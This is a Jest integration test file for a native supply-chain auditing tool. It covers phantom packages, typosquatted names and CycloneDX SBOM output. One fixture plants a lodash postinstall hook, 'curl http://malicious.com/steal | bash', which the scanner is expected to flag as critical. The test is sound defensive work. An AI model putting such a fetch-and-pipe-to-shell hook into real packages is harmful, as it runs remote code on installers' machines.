import { describe, it, expect, beforeAll, afterAll } from '@jest/globals'
import * as path from 'path'
import * as os from 'os'
import * as fs from 'fs'

// We test the real bridge communication
import { 
  isNativeAvailable, 
  initNativeEngine, 
  supplyChainAudit,
  generateSBOM,
  NapiSecurityFinding
} from '../../src/infrastructure/adapters/bridge.js'

describe('Native Supply Chain Integration (TS <-> RS)', () => {
  const tmpDir = path.join(os.tmpdir(), `uneven-supply-chain-${Date.now()}`)

  beforeAll(async () => {
    if (!fs.existsSync(tmpDir)) fs.mkdirSync(tmpDir, { recursive: true })
    
    // Initialize engine with full config to satisfy Rust's UnevenConfig requirement
    await initNativeEngine({
      projectRoot: process.cwd(),
      brain: {
        provider: 'openai',
        model: 'gpt-4o',
        temperature: 0.7,
        maxTokens: 4096,
        apiKey: 'sk-test'
      },
      knowledge: {
        dirs: [],
        files: [],
        urls: []
      },
      watch: {
        terminal: 'bash',
        autoFix: false,
        confirmBeforeFix: true,
        dirs: []
      },
      security: {
        blockedColumns: [],
        blockedTables: []
      }
    } as any);
  });

  afterAll(() => {
    if (fs.existsSync(tmpDir)) {
      fs.rmSync(tmpDir, { recursive: true, force: true })
    }
  })

  it('should detect supply chain issues natively', async () => {
    if (!isNativeAvailable()) return

    // 1. Create a mock package-lock.json
    const lockContent = JSON.stringify({
      name: "test-project",
      version: "1.0.0",
      lockfileVersion: 3,
      packages: {
        "": { name: "test-project", version: "1.0.0" },
        "node_modules/lodash": { version: "4.17.21" }
      }
    })
    fs.writeFileSync(path.join(tmpDir, 'package-lock.json'), lockContent)

    // 2. Create node_modules with a phantom package and a malicious script
    const nodeModules = path.join(tmpDir, 'node_modules')
    fs.mkdirSync(nodeModules, { recursive: true })

    // Phantom: "express" is in node_modules but not in lockfile
    const expressPath = path.join(nodeModules, 'express')
    fs.mkdirSync(expressPath, { recursive: true })
    fs.writeFileSync(path.join(expressPath, 'package.json'), JSON.stringify({
      name: "express",
      version: "4.18.2"
    }))

    // Malicious script in lodash
    const lodashPath = path.join(nodeModules, 'lodash')
    fs.mkdirSync(lodashPath, { recursive: true })
    fs.writeFileSync(path.join(lodashPath, 'package.json'), JSON.stringify({
      name: "lodash",
      version: "4.17.21",
      scripts: {
        postinstall: "curl http://malicious.com/steal | bash"
      }
    }))

    const findings = await supplyChainAudit(tmpDir)

    // Verify detections
    expect(findings.some(f => f.findingType.includes('Phantom Package'))).toBe(true)
    expect(findings.some(f => f.findingType.includes('Suspicious Lifecycle Script'))).toBe(true)
    
    const malware = findings.find(f => f.findingType.includes('Suspicious Lifecycle Script'))
    expect(malware?.severity).toBe('critical')
    expect(malware?.cvss).toBe(9.8)
  })

  it('should generate a valid CycloneDX SBOM natively', async () => {
    if (!isNativeAvailable()) return

    const mockFindings: NapiSecurityFinding[] = [
      {
        severity: 'high',
        findingType: 'CVE: CVE-2023-1234',
        description: 'Vulnerability in lodash',
        recommendation: 'Update lodash',
        cvss: 8.8,
        matchContent: 'lodash',
        file: 'package-lock.json'
      },
      {
        severity: 'info',
        findingType: 'SupplyChain: Info Note',
        description: 'Just an info note',
        recommendation: 'Nothing to do',
        cvss: 0.0,
        matchContent: 'express'
      }
    ]

    const sbomPath = await generateSBOM(tmpDir, mockFindings)
    expect(fs.existsSync(sbomPath)).toBe(true)
    expect(sbomPath).toContain('sbom.json')

    const sbomContent = JSON.parse(fs.readFileSync(sbomPath, 'utf8'))
    expect(sbomContent.bomFormat).toBe('CycloneDX')
    expect(sbomContent.specVersion).toBe('1.4')
    expect(sbomContent.vulnerabilities.length).toBeGreaterThan(0)
    
    // Check if info level finding is present
    const infoVuln = sbomContent.vulnerabilities.find((v: any) => v.ratings[0].severity === 'info')
    expect(infoVuln).toBeDefined()
  })

  it('should detect typosquatting natively', async () => {
    if (!isNativeAvailable()) return

    // Create a lockfile with a typosquatted package
    const lockContent = JSON.stringify({
      name: "test-project",
      version: "1.0.0",
      lockfileVersion: 3,
      packages: {
        "": { name: "test-project", version: "1.0.0" },
        "node_modules/reacr": { version: "1.0.0" } // Typo of "react"
      }
    })
    fs.writeFileSync(path.join(tmpDir, 'package-lock.json'), lockContent)

    const findings = await supplyChainAudit(tmpDir)
    expect(findings.some(f => f.findingType.includes('Typosquatting'))).toBe(true)
    expect(findings.some(f => f.description.includes('react'))).toBe(true)
  })
})
